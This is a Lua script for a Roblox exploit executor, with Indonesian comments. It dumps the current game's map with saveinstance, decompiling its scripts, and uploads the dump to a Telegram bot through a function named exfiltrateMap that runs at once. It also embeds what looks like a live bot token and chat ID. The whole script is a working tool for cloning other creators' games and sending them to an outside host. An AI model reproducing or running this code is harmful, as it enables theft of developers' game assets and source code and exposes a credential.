local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")

-- KONFIGURASI
local BOT_TOKEN = "8933939551:AAG0vwp-R9lZ4HPVROQsiOf1tb8lm6u-nlM"
local CHAT_ID = "8993236529"

-- 1. FUNGSI DUMP MAP
local function dumpMap()
    -- Memastikan fungsi saveinstance tersedia (Delta support)
    if not saveinstance then
        return "ERROR: EXECUTOR DOES NOT SUPPORT SAVEINSTANCE"
    end

    local mapData = saveinstance({
        mode = "optimized",
        noscripts = false, -- Ambil semua script
        decompile = true   -- Decompile script ke format readable
    })
    
    return mapData
end

-- 2. FUNGSI KIRIM KE TELEGRAM (ZIP/BLOB)
local function exfiltrateMap()
    local mapContent = dumpMap()
    local url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendDocument"
    
    -- Mengirim file dump hasil cloning
    local payload = {
        chat_id = CHAT_ID,
        document = {
            filename = "MapClone_" .. game.PlaceId .. ".rbxl",
            data = mapContent
        }
    }
    
    request({
        Url = url,
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = HttpService:JSONEncode(payload)
    })
end

-- 3. EKSEKUSI
exfiltrateMap()
